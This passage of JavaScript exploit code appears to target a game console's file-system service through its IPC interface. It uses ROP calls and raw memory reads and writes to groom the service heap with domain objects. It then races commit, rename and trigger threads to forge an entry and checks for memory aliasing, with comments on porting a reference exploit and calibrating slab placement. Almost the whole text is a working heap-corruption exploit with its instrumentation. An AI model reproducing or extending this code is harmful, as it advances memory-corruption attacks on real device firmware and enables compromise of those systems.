        read = ipcStorageRead(target.handle, offset, READBACK_BYTES, buffer);
    }

    if (!isSuccessfulStorageRead(read)) {
        return null;
    }

    let text = "";
    let untouched = true;

    for (let index = 0; index < READBACK_BYTES; index++) {
        const byte = Number(read8(buffer + BigInt(index))) & 0xff;

        if (byte !== READBACK_POISON) {
            untouched = false;
        }

        text += byte.toString(16).padStart(2, "0");
    }

    return untouched ? null : text;
}

function measureReadback(target, buffers, packet) {
    return {
        control: readStorageHex(target, 0, buffers[0], packet),
        alias: readStorageHex(target, ALIAS_OFFSET, buffers[1], packet)
    };
}

function hasCompleteReadback(readback) {
    return Boolean(readback && typeof readback.control === "string" &&
        typeof readback.alias === "string");
}

/*
 * A valid alias requires two successful reads whose relationship changed from the baseline.
 * Missing transport, CMIF or SFCO evidence is never treated as an unchanged alias.
 */
function classifyReadback(before, after) {
    if (!hasCompleteReadback(before) || !hasCompleteReadback(after)) {
        return "unreadable";
    }

    if (after.alias === after.control && before.alias !== before.control) {
        return "aliased";
    }

    if (after.alias === before.alias && after.control === before.control) {
        return "original";
    }

    return "changed";
}

function summarizeReadbacks(verdicts) {
    if (verdicts.length === 0) {
        return "skipped";
    }

    if (verdicts.includes("aliased")) {
        return "aliased";
    }

    if (verdicts.includes("unreadable")) {
        return "unreadable";
    }

    if (verdicts.includes("changed")) {
        return "changed";
    }

    return "original";
}

function planTriggerSends(steps, triggerStart, triggerEnd, readerSession, triggerHandle) {
    const indexes = [];
    const handles = [];

    steps.forEach((step, index) => {
        if (step.fn !== IPC_SEND_DISPATCHER) {
            return;
        }

        indexes.push(index);
        handles.push(index >= triggerStart && index < triggerEnd ? triggerHandle : readerSession);
    });

    return {indexes, handles};
}

/*
 * Empty the class-2 side of the pipeline and see whether a page comes back. The burst test
 * showed that pages return only when their whole slab is empty, and in the pipeline that means
 * closing everything at once: the fine burst, the parking pages, the children and the permanent.
 * Closing is asynchronous, so the counter is read before, right after, and after two yields.
 */
async function releasePipelineStage(readerSession, packet, arena, parts) {
    const before = sampleFree(readerSession, packet);
    const closed = [];

    for (const objectId of parts.block) {
        closed.push(closeDomainObjectNow(arena.session, objectId, packet) === 0 ? 1 : 0);
    }

    const fineCount = parts.fine && parts.fine.ok ? parts.fine.objects.length : 0;

    for (const objectId of (parts.fine && parts.fine.ok ? parts.fine.objects : [])) {
        closed.push(closeDomainObjectNow(arena.session, objectId, packet) === 0 ? 1 : 0);
    }

    let parked = 0;

    for (const page of parts.parking) {
        for (const objectId of page.objects) {
            if (closeDomainObjectNow(page.session, objectId, packet) === 0) {
                parked++;
            }
        }
    }

    const justClosed = sampleFree(readerSession, packet);

    await waitMs(RELEASE_SETTLE_MS);

    const afterWait = sampleFree(readerSession, packet);

    await waitMs(RELEASE_CONTROL_MS);

    const afterControl = sampleFree(readerSession, packet);

    note("8x release: block=" + parts.block.length + " fine=" + fineCount +
        " parking=" + parked +
        " failures=" + closed.filter(item => item === 0).length +
        " immediately=" + signedHex(before.ok && justClosed.ok
        ? justClosed.free - before.free : 0) +
        " after-wait=" + signedHex(before.ok && afterWait.ok
        ? afterWait.free - before.free : 0) +
        " control=" + signedHex(afterWait.ok && afterControl.ok
        ? afterControl.free - afterWait.free : 0) +
        " before=" + hex(before.ok ? before.free : 0) +
        " after=" + hex(afterControl.ok ? afterControl.free : 0));
}

/*
 * Step 7. The release and the kick always run, so this doubles as the 5d measurement when the
 * wave is disabled. The workers are only launched when a prepared wave is handed in.
 */
async function runPlacementWave({readerSession, packet, arena, block, prepared, fine, parking}) {
    /*
     * The readback baseline comes first, then a sample that absorbs the read's transient, so
     * `before` is taken on a quiet heap.
     */
    /*
     * Read the direct candidate and every domain target. The forged entry may land on any
     * target's buffer, so testing only the control session can turn a real hit into a miss.
     */
    const readbackHandles = prepared ? prepared.readbackHandles || [] : [];
    const readbackBefore = readbackHandles.length > 0
        ? readbackHandles.map(target =>
            measureReadback(target, prepared.readbackBufs, prepared.readbackPacket)) : null;

    if (readbackBefore) {
        sampleFree(readerSession, packet);
    }

    note("7 readback: storages=" + readbackHandles.length +
        " first=" + (readbackBefore ? readbackBefore[0].control : "?") +
        " alias=" + (readbackBefore ? readbackBefore[0].alias : "?"));

    const before = sampleFree(readerSession, packet);

    /*
     * The retained half, written here so the blocks are still dirty when the commit runs. The
     * file handle has been open since the ordinary phase and is closed right after.
     */
    let dirtyWrites = prepared ? prepared.dirtyWrites : -1;

    if (prepared?.dirtyFile) {
        for (let block = ORDINARY_COMMIT_BLOCKS; block < COMMIT_BLOCKS; block++) {
            if (writeDirtyData(prepared.dirtyFile, prepared.dirtyPacket,
                               prepared.commitSource, block * COMMIT_BLOCK_BYTES, 1) === 0) {
                dirtyWrites++;
            }
        }

        closeHandle(prepared.dirtyFile);
        prepared.dirtyFile = 0;
    }

    /*
     * Fill the path scratch slab before the release. Opening a file runs the same 0x301
     * normaliser a rename does, so these six opens take the chunks still free in the existing
     * class-42 slab; the two guard renames then have to carve, and the trigger's scratch
     * becomes the fifth chunk of a page. With the fill after the kick the run died there, so
     * it keeps the order that already produced the page-plus-four-chunks dose once.
     */
    let filled = 0;

    for (const path of prepared ? prepared.waveFillPaths : []) {
        if (ipcOpenFile(prepared.commitHandle, path, 2)) {
            filled++;
        }
    }

    const beforeRelease = sampleFree(readerSession, packet);
    let closeFailures = 0;

    /*
     * Everything class-2 goes at once. A page returns only once its whole slab is empty, so
     * closing the block alone returns nothing -- measured as release=0x0 on every run that did
     * it, while closing the block, the fine burst and the parking pages together returns about
     * 0xcd00. The wait below is what lets the free be applied at all: a kernel sleep of 8 ms
     * returns nothing, yielding to the game for 40 to 60 ms returns everything.
     */
    closeFailures = closeChildren(arena.session, block, packet);

    if (fine && fine.ok) {
        closeFailures += closeChildren(arena.session, fine.objects, packet);
    }

    for (const page of parking || []) {
        closeFailures += closeChildren(page.session, page.objects, packet);
    }

    /*
     * Let the close land. A thread sleep does not do it -- the free is applied when the game's
     * own file system traffic resumes -- so this yields instead, then repeats the same wait
     * with nothing closed to measure what the game churn does on its own.
     */
    await waitMs(RELEASE_SETTLE_MS);

    const releaseControl = sampleFree(readerSession, packet);

    await waitMs(RELEASE_CONTROL_MS);
    const released = sampleFree(readerSession, packet);
    const kick = openBurst(arena, packet, 1);
    const base = sampleFree(readerSession, packet);

    /*
     * The kick takes the page the block released, and has to give it back: the allocator only
     * returns a page once it is asked for and empty, so closing the 128 chunks alone changes
     * nothing. Left open, the kick keeps that page as a class-2 object and the guards' rename
     * scratch carves somewhere else entirely -- which is exactly what the dose showed, 0xCC0
     * at every run whatever the geometry. Closed here, the page is free again when the first
     * rename asks for its 0x301 scratch, and the scratch slab is the thing that takes it.
     */
    if (kick.ok && kick.objects.length > 0) {
        closeChildren(kick.session, kick.objects, packet);
    }


    if (!before.ok || !beforeRelease.ok || !released.ok || !base.ok) {
        const failed = [before, beforeRelease, released, base].find(sample => !sample.ok);

        note("7 wave: counter read failed (" + failed.stage + ": " + failed.detail + ")");
        return {kick, last: base};
    }

    const closeBytes = beforeRelease.ok && released.ok
        ? released.free - beforeRelease.free : 0;

    if (WAVE_RELEASE_ONLY) {
        note("7 wave release: block=" + block.length +
            " fine=" + (fine && fine.ok ? fine.objects.length : 0) +
            " parking=" + (parking || []).length +
            " failures=" + closeFailures +
            " immediately=" + signedHex(beforeRelease.ok && releaseControl.ok
            ? releaseControl.free - beforeRelease.free : 0) +
            " release=" + signedHex(closeBytes) +
            " control=" + signedHex(releaseControl.ok && released.ok
            ? released.free - releaseControl.free : 0) +
            " before=" + hex(beforeRelease.ok ? beforeRelease.free : 0) +
            " after=" + hex(released.ok ? released.free : 0));

        return {kick: null, last: released};
    }


    const kickBytes = base.free - released.free;
    const kickLabel = kick.ok ? kick.objects.length : 0;

    if (!prepared) {
        note("5d page release: close=" + signedHex(closeBytes) +
            " kick=" + signedHex(kickBytes) + " chunks=" + block.length +
            " closes=" + closeFailures + "/" + block.length + " (wave skipped)");

        return {kick, last: base};
    }

    const guards = prepared.guards;
    /*
     * Every guard, however many the wave was armed with. Hard-coding two of them created the
     * remaining workers and never launched or joined them, which is not something the join loop
     * can recover from.
     */
    const launched = [
        prepared.commit ? launchWaveWorker(prepared.commit, prepared.commitHandle) : null,
        ...guards.map(guard => launchWaveWorker(guard.worker, guard.handle)),
        launchWaveWorker(prepared.trigger, prepared.triggerHandles)
    ];

    note("7 wave: fill=" + filled + "/" + (prepared ? prepared.waveFillPaths.length : 0) +
        " after-fill=" + hex(beforeRelease.ok ? beforeRelease.free : 0) +
        " wait=" + hex(releaseControl.ok ? releaseControl.free : 0) +
        " churn=" + signedHex(beforeRelease.ok && releaseControl.ok
        ? releaseControl.free - beforeRelease.free : 0) +
        " base=" + hex(base.free) + " release=" + signedHex(closeBytes) +
        " kick=" + signedHex(kickBytes) + " launching=" + launched.length +
        " dirty=" + signedHex(dirtyWrites));

    const active = launched.filter(worker => worker !== null);

    /* Let every worker reach its gate before the signal, as the production wave does. */
    call_rop(F_Sleep, WAVE_SETTLE_NS);
    let commitLaunched = 0;

    if (prepared.commit) {
        note("7 stage: settle done, releasing the commit");
        call_rop(F_SignalToAddress, prepared.signal + BigInt(GATE_COMMIT_RELEASE), 1n, 0n, 0x7FFFFFFFn);

        if (MEASURE_COMMIT) {
            const slices = waitForWaveGate(prepared.signal + BigInt(DONE_COMMIT));

            note("8 commit duration: " + slices + " slices, " + (slices * 200) + " us");
            return {kick, last: base};
        }

        commitLaunched = waitForWaveGate(prepared.signal + BigInt(GATE_COMMIT_LAUNCHED));
        /*
         * No log here. The guards must be released a lead after the commit goes in flight, and
         * a log yields to the game loop for milliseconds: logged, the release landed after a
         * 14 ms commit had already returned, and the guards serialised.
         */
    }

    /*
     * The fork's order: the commit is in flight, then a release lead, then the guards. The
     * commit holds the save mutex for milliseconds, so both renames park with their buffers
     * allocated and the dose stops being an arrival race.
     */
    call_rop(F_Sleep, RELEASE_LEAD_NS);
    call_rop(F_SignalToAddress, prepared.signal + BigInt(GATE_GROUP_RELEASED), 1n, 0n, 0x7FFFFFFFn);

    let decision = null;
    let accounted = 0;

    if (prepared.gate) {
        /*
         * One payload step inside the window, and it has to be short: read the two replies,
         * compare against a band, write the verdict, release the worker. No logging here,
         * because a log yields to the game loop and the commit only holds the mutex so long.
         */
        accounted = waitForWaveGate(prepared.signal + BigInt(ACCOUNTING_DONE));
        decision = judgeAccounting(prepared, base);
        write64(prepared.decision, decision.abort ? 1n : 0n);
        call_rop(F_SignalToAddress, prepared.signal + BigInt(FIRE_GATE), 1n, 0n, 0x7FFFFFFFn);
    }

    const waited = waitForWaveGate(prepared.signal + BigInt(DONE_TRIGGER));
    /*
     * The commit's tail, in payload slices of 200 us: measured from here it is the part of the
     * hold that outlived the shot, which is the number that says whether the lead sits inside
     * the window or past it.
     */
    const hold = prepared.commit ? waitForWaveGate(prepared.signal + BigInt(DONE_COMMIT)) : 0;

    note("7 stage: trigger done=" + waited +
        " guards=" + (Number(read8(prepared.signal + BigInt(DONE_GUARD_BASE))) & 0xff) + "/" +
        (Number(read8(prepared.signal + BigInt(DONE_GUARD_BASE + 8))) & 0xff) +
        " trigger=" + (Number(read8(prepared.signal + BigInt(DONE_TRIGGER))) & 0xff));

    /*
     * A trigger that never finished left its packets holding the request, not a reply, so
     * they are not parsed: cmifReply would read the descriptor block as a result word.
     */
    const replies = guards.map(guard => describeWaveReply(guard.packet));
    const joined = active.map(worker => {
        const rc = waitRawThread(worker.handle, 2000000000n, prepared.waitBuf);

        if (rc === 0) {
            closeRawThread(worker.handle);
        }

        return rc === 0 ? 1 : 0;
    });
    const after = sampleFree(readerSession, packet);

    const accounting = waited > 0
        ? prepared.accounting.map(buffer => parseCounterReply(buffer))
        : prepared.accounting.map(() => failure("trigger", "no accounting reply"));
    const reported = accounting.map(reply => reply.ok ? base.free - reply.free : null);
    const readbackAfter = readbackBefore
        ? readbackHandles.map(target =>
            measureReadback(target, prepared.readbackBufs, prepared.readbackPacket)) : null;
    const verdicts = readbackAfter
        ? readbackAfter.map((after, index) =>
            classifyReadback(readbackBefore[index], after)) : [];
    const hit = verdicts.findIndex(item => item === "aliased");
    const verdict = summarizeReadbacks(verdicts);
    const triggerState = triggerTelemetry(prepared);

    note("7 wave release: close=" + signedHex(closeBytes) +
        " kick=" + signedHex(kickBytes) + " chunks=" + block.length +
        " closes=" + closeFailures + "/" + block.length +
        " kick-open=" + kickLabel + "/1");

    const packets = prepared.accounting.map(buffer => {
        const reply = cmifReply(buffer);
        const at = Number(reply.data);

        return "result=" + hex(Number(reply.result) >>> 0) + " start=" + hex(at) +
            " c0=" + hex(Number(read64(buffer + BigInt(at))) >>> 0) +
            " c5=" + hex(Number(read64(buffer + BigInt(at + 40))) >>> 0);
    });

    note("7 packets: " + packets.join(" | "));

    /*
     * The trigger's own cost, as the difference between the read taken right before the shot
     * and the one taken right after it: an existing slab charges its chunk size, a fresh page
     * charges a page plus the chunk. That number says which one happened.
     */
    const postCharge = reported[2];
    const shotCost = postCharge !== null && reported[1] !== null
        ? postCharge - reported[1] : null;
    const pathByte = prepared.gate ? Number(read8(prepared.triggerSource)) & 0xff : -1;
    const judged = decision ? decision.charges : [];

    note("7 shot: cost=" + (shotCost === null ? "?" : signedHex(shotCost)) +
        " post=" + (postCharge === null ? "?" : signedHex(postCharge)) +
        " aim=" + hex(TRIGGER_AIM) + " path=" + hex(TRIGGER_PATH_BYTES));
    note("7 gate: abort=" + (decision ? Number(decision.abort) : "ungated") +
        " would=" + (decision ? Number(decision.wouldAbort) : "?") +
        " accounting=" + accounted +
        " charges=" + judged.map(charge => charge === null ? "?" : signedHex(charge)).join(",") +
        " path=" + (pathByte === 0 ? "blanked" : hex(pathByte)) +
        " band=" + GATE_BANDS.map(band =>
        signedHex(band[0]) + ".." + signedHex(band[1])).join("|"));
    note("7 wave: charge=" + reported.map(charge =>
        charge === null ? "?" : signedHex(charge)).join(",") +
        " dose=" + (reported.some(charge => charge !== null &&
            GATE_BANDS.some(band => charge >= band[0] && charge <= band[1])) ?
        "in-band" : "off-band") +
        " replies=" + replies.join(",") +
        " waiting=" + waited + " joined=" + joined.join("/"));

    if (prepared.commit) {
        note("7 commit: launched=" + commitLaunched +
            " started=" + (Number(read8(prepared.signal + BigInt(START_COMMIT))) & 0xff) +
            " done=" + (Number(read8(prepared.signal + BigInt(DONE_COMMIT))) & 0xff) +
            " tailSlices=" + hold + " tailUs=" + (hold * 200) +
            " reply=" + describeWaveReply(prepared.commitPacket) +
            " dirty=" + signedHex(dirtyWrites));
    }

    note("7 trigger: " + triggerState +
        " reply=" + describeWaveReply(prepared.triggerPacket) +
        " readback=" + verdict +
        " hit=" + hit +
        " changed=" + verdicts.filter(item => item === "changed").length +
        " unreadable=" + verdicts.filter(item => item === "unreadable").length +
        "/" + verdicts.length +
        " per-target=" + verdicts.map((item, index) =>
        (readbackHandles[index].label || index) + ":" + item).join(","));

    return {kick, last: after.ok ? after : base};
}

/*
 * How many of one population a single session can hold before the service refuses. The cap is
 * per session, not global: the reservation groups open a fresh session for every 59 cmd-1200
 * objects, which is how the reference holds thousands of them. Anything we want to hold in
 * bulk therefore costs a session, not just an object.
 */
function growUntilFailure(name, arena, packet, command, limit, objectBytes) {
    const objects = [];
    let result = 0;

    for (let index = 0; index < limit; index++) {
        const opened = openDomainCommand(arena.session, arena.root, command, packet);

        result = opened.result;

        if (!opened.ok) {
            break;
        }

        objects.push(opened.object);
    }

    let closed = 0;

    for (const object of objects) {
        if (closeDomainObjectNow(arena.session, object, packet) === 0) {
            closed++;
        }
    }

    const pages = Math.ceil(objects.length * objectBytes / EXPECTED_PAGE_BYTES);

    return name + "=" + objects.length + (result ? "/" + hex(result) : "") +
        " closed=" + closed + "/" + objects.length + " pages~" + pages;
}

/*
 * The path command the documentation credits with a persistent 0x330 object: IFSP cmd 0x57
 * allocates one, copies 0x310 bytes of path and keeps it in the returned object. That is the
 * only population of the guards' own class we could hold, so its availability is worth one
 * send; the documented evidence is Switch 1 only, our firmware is not covered.
 */
/*
 * A domain command carrying one path descriptor. The domain header and the inner CMIF header
 * sit where `openDomainCommand` puts them; the descriptor follows, the way the guard's rename
 * does it on a flat session.
 */
function sendDomainPathCommand(session, root, command, source, length, packet) {
    prepPacket(packet, (4 | (1 << 16)) >>> 0, 12, [
        [16, 1], [18, 0x10], [20, root],
        [32, CMIF_MAGIC], [40, command]
    ]);
    write16(packet + 0x12n, 16n);
    writeXDesc(packet, 0x30, source, length);

    const transport = Number(sendIPC(session, packet)) >>> 0;

    if (transport !== 0) {
        return {transport, result: 0xFFFFFFFF, object: 0};
    }

    const result = Number(read32(packet + BigInt(DOMAIN_RESULT))) >>> 0;
    const objectId = Number(read32(packet + BigInt(DOMAIN_OBJECT))) >>> 0;

    return {transport, result, object: result === 0 ? objectId : 0};
}

function probePersistentPathObject(arena, packet) {
    const source = allocPage(0x400);

    if (!source) {
        return "unavailable";
    }

    writeStr(source, WAVE_DIR + "/persist");

    const opened = sendDomainPathCommand(arena.session, arena.root, PERSIST_CMD, source, 0x310,
                                         packet);

    return "result=" + hex(opened.result) + " object=" + hex(opened.object || 0);
}

/*
 * The groom's volumes are derived from what the allocator reports, never from the reference's
 * byte counts. Our heap enters with roughly 96 pages more than the fork's and its objects have
 * different sizes, so every constant copied from it lands at the wrong address; the shape of
 * the construction is what transfers. The invariant the plan aims at is the one the fork's own
 * calibration produced: after the pressure, the only free extent large enough for the target
 * span is the one directly above the control page.
 */
function planGroom(entryFree) {
    const pagesFree = Math.floor(entryFree / EXPECTED_PAGE_BYTES);
    const slack = entryFree - pagesFree * EXPECTED_PAGE_BYTES;
    const spanPages = Math.ceil(ORDER.targets * TARGET_BYTES_ESTIMATE / EXPECTED_PAGE_BYTES);

    return {
        entryFree,
        pagesFree,
        slack,
        alignObjects: Math.ceil(slack / 0x20),
        spanPages,
        keepPages: 1 + spanPages + GROOM_TAIL_PAGES
    };
}

/*
 * T1: can the class-51 bin be drained on our heap? The fork keeps four light and thirty-five
 * heavy command-200 objects alive before it opens its targets, across several domain roots.
 * The probe's single arena stops at ten targets and every target reuses a cached chunk, so the
 * target span is never carved and the 0x340 aim has no run to land in. This runs the saturation
 * alone, opens fifteen targets, and logs each delta: a `front` delta is a target that carved a
 * page. Nothing here writes a path or fires a wave.
 */
async function runTargetSaturation(readerSession, packet, entryFree) {
    note("T1 saturation gate: roots=" + T1_ROOT_COUNT +
         " phase=" + T1_SATURATION_LIGHT + "+" + T1_SATURATION_HEAVY +
         " targets=" + T1_TARGETS + "; no wave, no write");

    const created = createArenas(T1_ROOT_COUNT, packet);

    if (!created.ok) {
        note("T1 FATAL: " + created.detail);
        return;
    }

    const arenas = created.arenas;
    const usage = createRootUsage(arenas.length);
    const opened = [];
    const warmup = [];
    const targetRows = [];
    const parkingArena = createArena(packet);
    let parking = null;
    let parkingLeft = 0;

    try {
        let before = sampleFree(readerSession, packet);

        if (!before.ok) {
            note("T1 FATAL: entry read " + before.detail);
            return;
        }

        note("T1 roots=" + arenas.length + " entry=" + hex(before.free));

        /*
         * The normalization objects sit on the second root, as in the fork. They are the
         * light population the target dependencies resolve through.
         */
        const normalized = openOnRoot(arenas[1], usage, 1, opened, LIGHT_CMD,
                                      T1_NORMALIZATION_LIGHT, packet, "normalize");

        if (!normalized.ok) {
            note("T1 FAIL: " + normalized.detail);
            return;
        }

        let after = sampleFree(readerSession, packet);

        note("T1 " + describeStep("normalize", before, after,
                                  "light=" + T1_NORMALIZATION_LIGHT));

        /*
         * The warm-up consumes the partial class-51 span and gives it back. The fork replaces
         * one heavy object by a light one before retiring the whole warm-up, because the
         * replacement is what moves the phase of the next span.
         */
        before = after;

        const warmed = openOnRoot(arenas[0], usage, 0, warmup, HEAVY_CMD,
                                  T1_PRIMER_HEAVY, packet, "warmup");

        if (!warmed.ok) {
            note("T1 FAIL: " + warmed.detail);
            return;
        }

        const warmReplaced = warmup.shift();

        if (warmReplaced) {
            closeDomainObjectNow(warmReplaced.arena.session, warmReplaced.object, packet);
            usage.byRoot[0].heavy--;
            usage.byRoot[0].total--;
        }

        const warmLight = openOnRoot(arenas[0], usage, 0, warmup, LIGHT_CMD, 1, packet,
                                     "warmup-light");

        if (!warmLight.ok) {
            note("T1 FAIL: " + warmLight.detail);
            return;
        }

        for (const item of warmup) {
            closeDomainObjectNow(item.arena.session, item.object, packet);
            usage.byRoot[0].heavy -= item.command === HEAVY_CMD ? 1 : 0;
            usage.byRoot[0].total--;
        }

        warmup.length = 0;

        after = sampleFree(readerSession, packet);

        note("T1 " + describeStep("warmup retired", before, after));

        /*
         * The retained primers stay alive: seven heavy and one light. They are part of the
         * saturation population the fork keeps while it opens its targets.
         */
        before = after;

        const primed = openOnRoot(arenas[0], usage, 0, opened, HEAVY_CMD,
                                  T1_PRIMER_HEAVY, packet, "primer");

        if (!primed.ok) {
            note("T1 FAIL: " + primed.detail);
            return;
        }

        const primerHeavyStart = opened.length - T1_PRIMER_HEAVY;
        const replacedPrimer = opened.splice(primerHeavyStart, 1)[0];

        if (replacedPrimer) {
            closeDomainObjectNow(replacedPrimer.arena.session, replacedPrimer.object, packet);
            usage.byRoot[0].heavy--;
            usage.byRoot[0].total--;
        }

        const primerLight = openOnRoot(arenas[0], usage, 0, opened, LIGHT_CMD, 1, packet,
                                       "primer-light");

        if (!primerLight.ok) {
            note("T1 FAIL: " + primerLight.detail);
            return;
        }

        after = sampleFree(readerSession, packet);

        note("T1 " + describeStep("primers", before, after,
                                  "heavy=" + (T1_PRIMER_HEAVY - 1) + " light=1"));

        /*
         * The saturation itself. Four light objects and thirty-five heavy ones stay alive,
         * spread over the roots; this is the population the probe was missing.
         */
        before = after;

        const saturationLight = openAcrossRoots(arenas, usage, opened, LIGHT_CMD,
                                                T1_SATURATION_LIGHT, packet,
                                                "saturation-light");

        if (!saturationLight.ok) {
            note("T1 FAIL: " + saturationLight.detail);
            return;
        }

        const saturationHeavy = openAcrossRoots(arenas, usage, opened, HEAVY_CMD,
                                                T1_SATURATION_HEAVY, packet,
                                                "saturation-heavy");

        if (!saturationHeavy.ok) {
            note("T1 FAIL: " + saturationHeavy.detail);
            return;
        }

        after = sampleFree(readerSession, packet);

        note("T1 " + describeStep("saturation", before, after,
                                  "light=" + T1_SATURATION_LIGHT +
                                  " heavy=" + T1_SATURATION_HEAVY));

        /*
         * The parking page is the fork's class-2 chunk hole. Seven chunks are released before
         * each target, so the class-2 arena keeps the phase the target span is carved under.
         * A missing parking page is not fatal: the targets still measure the class-51 bin.
         */
        if (parkingArena) {
            parking = openBurst(parkingArena, packet, PAGE_OBJECTS);

            if (!parking.ok) {
                note("T1 parking unavailable (" + parking.detail +
                     "); targets run without the per-target release");
                parking = null;
            } else {
                parkingLeft = parking.objects.length;
                note("T1 parking objects=" + parkingLeft);
            }
        } else {
            note("T1 parking root unavailable; targets run without the per-target release");
        }

        before = sampleFree(readerSession, packet);

        for (let index = 0; index < T1_TARGETS; index++) {
            if (parking && parkingLeft > 0) {
                const releases = Math.min(TARGET_PARKING_RELEASE, parkingLeft);

                for (let release = 0; release < releases; release++) {
                    const object = parking.objects.pop();

                    closeDomainObjectNow(parking.session, object, packet);
                }

                parkingLeft -= releases;
            }

            const rootIndex = chooseRoot(usage, HEAVY_CMD);

            if (rootIndex < 0) {
                note("T1 target " + index + " has no root capacity");
                break;
            }

            const targetBefore = sampleFree(readerSession, packet);

            if (!targetBefore.ok) {
                note("T1 target " + index + " counter read " + targetBefore.detail);
                break;
            }

            const target = openDomainCommand(arenas[rootIndex].session, arenas[rootIndex].root,
                                             HEAVY_CMD, packet);

            if (!target.ok) {
                note("T1 target " + index + " failed result=" + hex(target.result));
                break;
            }

            const targetAfter = sampleFree(readerSession, packet);
            const delta = targetAfter.ok ? targetBefore.free - targetAfter.free : null;
            const cost = classifyTargetCost(delta, TARGET_BYTES_ESTIMATE);

            usage.byRoot[rootIndex].total++;
            usage.byRoot[rootIndex].heavy++;
            opened.push({arena: arenas[rootIndex], object: target.object, command: HEAVY_CMD});
            targetRows.push({index, root: rootIndex, delta, cost});

            note("T1 target " + index + ": root=" + rootIndex +
                 " delta=" + (delta === null ? "?" : signedHex(delta)) + " " + cost);

            if (cost === "front") {
                break;
            }
        }

        const fronts = targetRows.filter(row => row.cost === "front");
        const cached = targetRows.filter(row => row.cost === "cached").length;
        const between = targetRows.filter(row => row.cost === "between").length;
        const firstFront = fronts.length > 0 ? fronts[0].index : -1;

        note("T1 SUMMARY: targets=" + targetRows.length + " front=" + fronts.length +
             " first-front=" + (firstFront < 0 ? "none" : firstFront) +
             " cached=" + cached + " between=" + between);

        if (fronts.length === 0) {
            note("T1 VERDICT: no target carved a page; " + T1_SATURATION_LIGHT + "+" +
                 T1_SATURATION_HEAVY + " on " + T1_ROOT_COUNT +
                 " roots did not drain the class-51 bin. Do not port the 255/127 synchronizer yet.");
        } else {
            note("T1 VERDICT: class-51 saturated; first front at target " + firstFront +
                 "; next step is the 255/127 synchronizer and the 0x340 wave.");
        }
    } finally {
        for (const item of warmup) {
            closeDomainObjectNow(item.arena.session, item.object, packet);
        }

        if (parking) {
            releaseBurst(parking, packet);
        }

        const failures = closeOpened(opened, packet);

        for (const arena of arenas) {
            closeHandle(arena.session);
        }

        if (parkingArena) {
            closeHandle(parkingArena.session);
        }

        const recovered = await reconcileHeap(readerSession, packet,
                                              Math.max(ENTRY_FREE_MIN,
                                                       entryFree - RECOVERY_SLACK));

        note("T1 cleanup: failures=" + failures +
             " free=" + (recovered.ok ? hex(recovered.free) : "read-error") +
             " recovered=" + (recovered.ok ? "yes/" + recovered.attempts : "no/" + recovered.attempts));
    }
}

/*
 * Steps 0 to 6 of the fork's placement, in its order, each one measured before the next
 * starts. Nothing here writes a path: every allocation is a domain object, so a step that
 * does not match its prediction stops the pipeline instead of corrupting a later one.
 */
async function runGroomingPipeline(readerSession, packet) {
    const step = (label, sample, remark) =>
        log(describeStep(label, last, sample, remark));
    let last = sampleFree(readerSession, packet);
    const sampleEntry = last.ok ? last.free : 0;

    if (!last.ok) {
        note("PIPELINE: entry read failed (" + last.detail + ")");
        return;
    }

    const arena = createArena(packet);

    if (!arena) {
        note("PIPELINE: could not open the arena session");
        return;
    }

    note("0 recount free=" + hex(last.free) + " arena root=" + hex(arena.root));

    /*
     * The capacity measurements close their objects but the pages never come back to the
     * counter, so a run that measures them and then grooms works on a heap it destroyed. They
     * are therefore a mode of their own, and the run stops after them.
     */
    if (RUN_CLASS42_PROBE) {
        await probeClass42(readerSession, packet);
        return;
    }

    if (RUN_PERSIST_PROBE) {
        await probePersistFramings(readerSession, packet, arena);
        return;
    }

    if (RUN_BURST_STAGE) {
        await probeBurstStage(readerSession, packet, arena);
        return;
    }

    if (RUN_RELEASE_STAGE) {
        await probeReleaseStage(readerSession, packet, arena);
        return;
    }

    if (RUN_RELEASE_PROBE) {
        await probeRelease(readerSession, packet, arena);

        const afterRelease = sampleFree(readerSession, packet);

        note("1g release probe done: free=" + (afterRelease.ok ? hex(afterRelease.free) : "?") +
            " entry=" + hex(last.free));
        return;
    }

    if (RUN_CAPACITY) {
        note("0a capacity: " + growUntilFailure("cmd2", arena, packet, LIGHT_CMD,
                                                CAPACITY_LIMIT, 0x1B48));
        note("0a capacity: " + growUntilFailure("cmd200", arena, packet, HEAVY_CMD,
                                                CAPACITY_LIMIT, 0x1B30));
        note("0a capacity: " + growUntilFailure("cmd1200", arena, packet, RESERVE_CMD,
                                                CAPACITY_LIMIT, 0xD0));
        note("0a persist: " + probePersistentPathObject(arena, packet));

        const afterCapacity = sampleFree(readerSession, packet);

        note("0a capacity done: free=" + (afterCapacity.ok ? hex(afterCapacity.free) : "?") +
            " entry=" + hex(last.free) + " (pages are not returned by closing)");
        return;
    }

    /*
 * Eight renames in a row, no settle between them, so the charges accumulate and the first page
 * carve stands out. Then one settle, to see whether any of it comes back: a chunk is freed when
 * its request completes, but the counter only credits a slab once it is empty.
 */
    async function probeClass42(readerSession, packet) {
        const mount = getMountHandle("save");
        const source = allocPage(PATH_BYTES + 0x100);
        const destination = allocPage(PATH_BYTES + 0x100);
        const handle = mount ? cloneObject(mount.handle, mount.objId) : 0;

        if (!handle || !source || !destination) {
            note("1r class42: buffers or session unavailable");
            return;
        }

        const start = sampleFree(readerSession, packet);
        let previous = start;

        note("1r class42: start free=" + hex(start.ok ? start.free : 0) +
        " steps=" + CLASS42_PROBE_STEPS);

        for (let index = 0; index < CLASS42_PROBE_STEPS; index++) {
            writeStr(source, WAVE_DIR + "/absent" + index);
            writeStr(destination, WAVE_DIR + "/absentx" + index);
            buildGuardPacket(packet, source, destination);

            const transport = Number(sendIPC(handle, packet)) >>> 0;
            const result = transport === 0 ? Number(cmifReply(packet).result) >>> 0 : null;
            const after = sampleFree(readerSession, packet);
            const delta = previous.ok && after.ok ? previous.free - after.free : null;

            note("1r rename " + (index + 1) + ": transport=" + hex(transport) +
            " result=" + (result === null ? "?" : hex(result)) +
            " delta=" + (delta === null ? "?" : signedHex(delta)) +
            " carve=" + (delta !== null && delta >= 0x1000 ? "yes" : "no"));

            previous = after;
        }

        await waitMs(RELEASE_SETTLE_MS);

        const settled = sampleFree(readerSession, packet);

        note("1r class42: total=" + signedHex(start.ok && previous.ok
            ? previous.free - start.free : 0) +
        " settled=" + signedHex(previous.ok && settled.ok
            ? settled.free - previous.free : 0) +
        " free=" + hex(settled.ok ? settled.free : 0));

        closeHandle(handle);
    }

    /*
 * Which framing of the persistent-object command this build accepts. The reference note (T69.1)
 * names command 0x57 as allocating a live 0x330 object; a path descriptor answered 0x25a0b at
 * the transport layer and took the session down with it, which is a refusal before the service
 * is ever reached. So each variant gets a fresh session converted to a domain: a rejected frame
